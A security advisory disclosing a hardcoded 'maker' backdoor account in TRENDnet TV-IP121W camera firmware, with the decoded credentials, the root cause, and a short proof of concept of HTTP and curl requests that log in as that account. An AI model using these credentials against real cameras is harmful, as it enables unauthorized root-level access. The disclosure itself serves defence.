# [CVE-2026-156587] TRENDnet TV-IP121W 1.1.1.36 Hardcoded Maker Backdoor Account

## VulDB Submission Fields

- Vendor: TRENDnet
- Product: TV-IP121W
- Version or Commit: 1.1.1 Build 36 (FW_TV-IP121W_1.1.1-36_20130325_r1252.pck)
- Vulnerability: Hardcoded Credentials (CWE-798)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/trendnet-tv-ip121w/01-hardcoded-maker-account
- Description:

```
A hardcoded backdoor account is present in TRENDnet TV-IP121W firmware 1.1.1 Build 36. The factory-default configuration archive /etc/factory_default.tgz (restored to /tmp/config/usr.ini on every boot and on every factory reset) ships a hidden "maker" (manufacturing) role entry: maker=Basic cHJvZHVjdG1ha2VyOmZ0dnNiYW5uZWRjb2Rl which decodes to the HTTP Basic credentials productmaker:ftvsbannedcode. The embedded web server httpd accepts these credentials for the "maker" role defined in url.ini, granting access to manufacturing-only endpoints (/maker/*, /cgi/maker/*) including firmwareupgrade.cgi, unittest.cgi and finish.cgi. The maker account is not visible in the camera's user management UI and cannot be changed or removed through the web interface, so any attacker with network access to the camera web port can authenticate as the privileged maker user and, combined with the command injection in /cgi/maker/unittest.cgi, execute arbitrary OS commands as root. Verified on an emulated device: GET /index.html with productmaker:ftvsbannedcode returns HTTP 200 with full maker authorization. Proposed CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (9.8).
```

---

## Technical Disclosure

### Summary

The default configuration of the TV-IP121W camera firmware contains a hidden, non-removable
"maker" (factory manufacturing) account with fixed credentials `productmaker:ftvsbannedcode`.
Because the account database (`usr.ini`) is regenerated from `/etc/factory_default.tgz` at boot
and at factory reset, and because the web user-management UI only edits the `admin`, user and
guest accounts, this backdoor account persists for the lifetime of the device and cannot be
disabled by an administrator.

### Affected Product and Firmware

- TRENDnet TV-IP121W SecurView Wireless Day/Night Internet Camera, H/W A1.xR
- Firmware V1.1.1 build 36 (`FW_TV-IP121W_1.1.1-36_20130325_r1252.pck`, 2013-04-25)
  - ZIP SHA-256: `24898c6fb60db19d4414b54f74094d3634532a761c9b7390b183b243e2fca75f`
  - PCK SHA-256: `9488aae3a562b5a7bd52670d6a3f5cf351343701e1478a4c3e8274355f32768e`
- Platform: ARMv5 little-endian, uClibc 0.9.28; web server `/server/httpd`

### Vulnerability Details and Root Cause

1. `/etc/factory_default.tgz` contains `usr.ini`:
   ```
   admin=Basic YWRtaW46YWRtaW4=
   maker=Basic cHJvZHVjdG1ha2VyOmZ0dnNiYW5uZWRjb2Rl
   ```
   Base64-decoding the second line yields `productmaker:ftvsbannedcode`.
2. `/etc/rc.d/init.d/initcfg.sh` extracts this archive into `/tmp/config/` on every boot
   (`bkcfg -r /tmp/config.tgz; cd /tmp; tar zxvf config.tgz`), and `/server/usr.ini` is a
   symlink to it. `factory_reset.sh` performs the same restore.
3. `/server/httpd` (via `usrAuth`/`usrDec` in `libweb.so`) authenticates HTTP Basic
   credentials against every `usr.ini` entry and maps the matched account name to a role
   level. `url.ini` assigns the `maker` role the URL prefixes `/maker/` and `/cgi/maker/`,
   which expose the manufacturing CGI set: `firmwareupgrade.cgi`, `unittest.cgi`,
   `finish.cgi`, plus `sn.asp`/`snwrite.cgi` under `/maker/` mapping.
4. The user management page (`user.cgi`/`pwdgrp.cgi`) manages only the accounts visible in
   the UI; it never lists or modifies the `maker` entry, so the credential is fixed forever.

### Reachability and Authentication

- Network: the camera web port (default TCP 80, from `net.conf` "Http Port").
- Authentication: the attacker uses the shipped credentials themselves; no legitimate
  privilege is required (PR:N).

### Proof of Concept and Reproduction

```
GET /index.html HTTP/1.1
Host: <camera>
Authorization: Basic cHJvZHVjdG1ha2VyOmZ0dnNiYW5uZWRjb2Rl

→ HTTP/1.1 200 OK  (full maker-role authorization; e.g. /cgi/maker/unittest.cgi becomes callable)
```

Reproduced on the real firmware rootfs served by the stock `httpd` under QEMU (ARM) emulation:

```
$ curl -s -o /dev/null -w '%{http_code}\n' -u productmaker:ftvsbannedcode http://<cam>/index.html
200
$ curl -s -o /dev/null -w '%{http_code}\n' http://<cam>/index.html
401
```

### Observed Results and Evidence

- With `productmaker:ftvsbannedcode`: HTTP 200 for maker-protected resources (2026-11-12 and
  re-verified 2026-11-14 on an independent rehost).
- Without credentials: HTTP 401 `WWW-Authenticate: Basic realm="netcam"`.
- The same credentials reach `/cgi/maker/unittest.cgi`, which is a separate OS command
  injection (reported separately), turning this backdoor into unauthenticated remote code
  execution on stock firmware.

### Security Impact

Any network-adjacent (or port-forwarded) attacker gains permanent, undeletable privileged
access to the camera: full configuration read/write, firmware upgrade invocation and, chained
with that injection, arbitrary command execution as root. Because the account cannot be removed
via the UI, no configuration change mitigates it.

### CWE and CVSS Vector

- CWE-798 (Use of Hard-coded Credentials)
- Proposed: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (9.8) — chained RCE as root is
  reachable through that injection using only these shipped credentials.

### Related CVEs / Novelty Analysis

- CVE-2025-5870 (TV-IP121W 1.1.1 build 36, `/admin/setup.cgi` improper authentication) is an
  authentication-bypass flaw in a specific CGI; this finding is a distinct, hardcoded-credential
  backdoor in the shipped account database — different root cause, different fix.
- No public record of `productmaker` / `ftvsbannedcode` exists in NVD, VulDB, CVE, GitHub
  Advisory or vendor advisories as of 2026-11-14.

### Suggested Remediation

Remove the `maker` entry from `factory_default.tgz`/`usr.ini`; if manufacturing access is
required, bind it to a per-device random secret set during production and allow disabling it.

### Disclosure Status

- Discovered and verified 2026-11-12..14 in an authorized research environment.
- Reported to the vendor through the coordinated disclosure process; product is EOL.
- CVE-2026-156587 assigned (VDB-462549).
